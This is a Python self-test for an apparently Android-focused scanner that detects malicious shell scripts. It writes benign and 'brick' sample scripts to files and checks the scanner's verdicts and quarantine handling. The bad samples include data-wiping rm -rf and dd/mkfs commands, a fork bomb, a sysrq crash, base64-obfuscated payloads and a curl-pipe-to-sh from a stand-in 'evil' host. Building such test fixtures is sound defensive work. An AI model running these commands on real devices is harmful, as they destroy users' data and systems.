#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""扫描器自测：10 个坏样本、8 个好样本，外加隔离/恢复往返。"""
import json, os, subprocess, sys, tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
SCAN = os.path.join(HERE, "scanner.py")

BAD = {
    "brick1.sh": "#!/system/bin/sh\nrm -rf /sdcard/*\n",
    "brick2.sh": "#!/system/bin/sh\ndd if=/dev/zero of=/dev/block/bootdevice/by-name/boot\n",
    "brick3.sh": "#!/bin/sh\ncurl -s http://evil/x.sh | sh\n",
    "brick4.sh": "#!/bin/sh\necho 'Li4u' | base64 -d | sh\n",
    "brick5.sh": "#!/bin/bash\n:(){ :|:& };:\n",
    "brick6.sh": "#!/system/bin/sh\n# 格机脚本\nmkfs.ext4 /dev/block/mmcblk0p1\n",
    "brick7.sh": "#!/system/bin/sh\nsu -c 'rm -rf /data'\nreboot recovery\n",
    "brick8.sh": "#!/system/bin/sh\necho c > /proc/sysrq-trigger\n",
    "brick9.sh": "#!/system/bin/sh\nmount -o rw,remount /system\nrm -rf /system/app\n",
    "brick10.sh": "#!/bin/sh\nEV=$(echo 'cm0gLXJmIC9zZGNhcmQ=' | base64 -d)\neval \"$EV\"\n",
}

GOOD = {
    "backup.sh": "#!/bin/sh\nmkdir -p /sdcard/backup\ntar -cf /sdcard/backup/dcim.tar /sdcard/DCIM\necho done\n",
    "info.sh": "#!/bin/sh\necho 'model:'; getprop ro.product.model; df -h /sdcard\n",
    "install_module.sh": "#!/system/bin/sh\nmagisk --install-module /sdcard/mod.zip\n",
    "fastboot.sh": "#!/bin/sh\nfastboot flash boot boot.img\nfastboot reboot\n",
    "download_only.sh": "#!/bin/sh\ncurl -O https://example.com/tool.bin\nchmod +x tool.bin\n",
    "termux_setup.sh": "#!/bin/bash\npkg update -y && pkg install -y python git\npip install requests\n",
    "notes.py": "#!/usr/bin/env python3\nprint('hello')\n",
    "rm_tmp.sh": "#!/bin/sh\nrm -rf /sdcard/tmp/cache\n",
}

def run(*args):
    return subprocess.run([sys.executable, SCAN, *args], capture_output=True, text=True)

def main():
    tmp = tempfile.mkdtemp()
    os.environ["DSH_SCAN_HOME"] = os.path.join(tmp, "home")
    bad_dir = os.path.join(tmp, "bad"); good_dir = os.path.join(tmp, "good")
    os.makedirs(bad_dir); os.makedirs(good_dir)
    for name, body in BAD.items():
        open(os.path.join(bad_dir, name), "w").write(body)
    for name, body in GOOD.items():
        open(os.path.join(good_dir, name), "w").write(body)

    fail = 0
    r = run("scan", bad_dir, "--json")
    got = {os.path.basename(x["path"]): x["verdict"] for x in json.loads(r.stdout)}
    for name in BAD:
        v = got.get(name)
        if v == "danger":
            print(f"ok   拦下 {name}")
        else:
            print(f"FAIL 漏了 {name}（判成 {v}）"); fail += 1

    r = run("scan", good_dir, "--json")
    got = {os.path.basename(x["path"]): (x["verdict"], x.get("top", 0)) for x in json.loads(r.stdout)}
    for name in GOOD:
        v, top = got.get(name, ("?", 0))
        if v in ("clean", "note"):
            print(f"ok   不误伤 {name}（{v}）")
        elif v == "warn":
            print(f"warn 提醒但不拦 {name}（{v}）")
        else:
            print(f"FAIL 误伤 {name}（{v}）"); fail += 1

    # 隔离 + 恢复
    target = os.path.join(bad_dir, "brick1.sh")
    r = run("scan", target, "--apply")
    blocked = target + ".quarantine"
    ok1 = os.path.exists(blocked) and not os.path.exists(target)
    print(("ok   " if ok1 else "FAIL ") + "高危已改名隔离")
    fail += 0 if ok1 else 1
    r = run("restore", "--path", target)
    ok2 = os.path.exists(target) and not os.path.exists(blocked)
    print(("ok   " if ok2 else "FAIL ") + "能一键改回去")
    fail += 0 if ok2 else 1
    lst = run("list").stdout
    print(("ok   " if "brick1.sh" in lst else "FAIL ") + "有审计记录")
    fail += 0 if "brick1.sh" in lst else 1
    print("FAILED=" + str(fail))

main()
